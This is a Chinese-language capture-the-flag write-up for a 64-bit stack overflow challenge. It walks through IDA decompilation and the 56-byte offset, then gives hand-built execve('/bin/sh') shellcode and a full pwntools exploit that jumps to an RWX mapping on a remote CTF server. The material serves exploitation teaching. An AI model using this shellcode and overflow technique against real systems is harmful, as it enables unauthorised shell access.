# 分析

## ida反编译代码



```
int __fastcall main(int argc, const char **argv, const char **envp)
{
  _BYTE v4[40]; // [rsp+0h] [rbp-30h] BYREF
  void *buf; // [rsp+28h] [rbp-8h]

  init(a1: argc, a2: argv, a3: envp);
  buf = mmap(addr: (void *)0x233000, len: 0x1000u, prot: 7, flags: 34, fd: -1, offset: 0);
  puts(s: "Hello my friend.Any gift for me?");
  read(fd: 0, buf, nbytes: 0x100u);
  puts(s: "Anything else?");
  read(fd: 0, buf: v4, nbytes: 0x100u);
  puts(s: "Ok.See you!");
  return 0;
}
```

初始化v4是40字节

申明一个bug，8字节

栈帧

```
v4[40]       40 字节
buf 指针      8 字节
saved rbp     8 字节
────────────────────
合计         56 字节
```



```
  buf = mmap(addr: (void *)0x233000, len: 0x1000u, prot: 7, flags: 34, fd: -1, offset: 0);
```

mmap：内存映射，

第一个参数，addr，表示内存从哪里开始

第二个参数len。内存的大小，1000表示4096个字节

第三个参数prot。内存有什么权限，



```
PROT_READ  = 1  // 可读
PROT_WRITE = 2  // 可写
PROT_EXEC  = 4  // 可执行
```

7则表示

```
PROT_READ | PROT_WRITE | PROT_EXEC
```

可读，可写，可执行

这个内存是非常关键的

后面的参数不重要。



```
  read(fd: 0, buf, nbytes: 0x100u);
```

buf是1000的大小，写100的大小，没溢出



```
  read(fd: 0, buf: v4, nbytes: 0x100u);
```

v4是40的大小，但是写的却是256的大小，溢出

因此，需要两次写入，第一次写入shell，第二次写入执行，即可获取shell

## shell代码



首先，

![](asset/新快捷方式.png)

发现没有system使用，那么需要自己构造shell了，没有system，需要使用，**`execve`**  

execve需要调用三个参数

execve("bin/sh",0,0)

考虑 的系统调用规则

rax = 系统调用号

rdi = 第 1 个参数

rsi = 第 2 个参数

rdx = 第 3 个参数

第二个参数和第三个参数是0

```
xor rsi,rsi
xor rdx,rdx
```



首先慢慢来，

### 第一个参数

先把字符串写入到rdi，

```
mov rdi, "/bin/sh"
```

把rdi入栈

```
push rdi
```

这个时候，rsp指针指向的是字符串的地址，

接着，rsp入栈，就是把字符串地址入栈

```
push rsp
```

弹出字符串地址到rdi中

```
 pop rdi
```

rdi就是存放的字符串的地址

### 第二个参数

```
 xor rsi, rsi
```



设置为0

## 第三个参数



```
cdq
```



准备调用  ; 0x3b = 59 = execve

```
push 0x3b
pop rax
```

最后的代码

```
mov rdi, "/bin/sh"
push rdi
push rsp
pop rdi
xor rsi, rsi
push 0x3b
pop rax
cdq
syscall
```

cdq不是无条件把 rdx 清零，而是根据当前 eax 的正负设置 edx。此时你还没有设置 rax = 59，所以 需要在cdq之前，设置rax为正

在python代码中，可以这样，

```
shellcode = bytes.fromhex(
    '4831f6'                # xor rsi, rsi
    '56'                    # push rsi
    '48bf2f62696e2f2f7368'  # mov rdi, "/bin//sh"
    '57'                    # push rdi
    '54'                    # push rsp
    '5f'                    # pop rdi
    '6a3b'                  # push 0x3b
    '58'                    # pop rax
    '99'                    # cdq
    '0f05'                  # syscall
)

```



# python代码

```
from pwn import *

context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'debug'

host = 'f7mp7m3bqknkbn5wlli2ny3f4q.env.ctf2.wetolink.com'
port = 9997
io = remote(host, port, ssl=True, sni=host)
shellcode = bytes.fromhex(
    '4831f6'                # xor rsi, rsi
    '56'                    # push rsi
    '48bf2f62696e2f2f7368'  # mov rdi, "/bin//sh"
    '57'                    # push rdi
    '54'                    # push rsp
    '5f'                    # pop rdi
    '6a3b'                  # push 0x3b
    '58'                    # pop rax
    '99'                    # cdq
    '0f05'                  # syscall
)



# 第一次输入：把 shellcode 写入 0x233000
io.sendlineafter(b'gift for me?', shellcode)

# 第二次输入：覆盖 main 的返回地址
payload = b'A' * 56 + p64(0x233000)
io.sendlineafter(b'Anything else?', payload)

io.interactive()
```



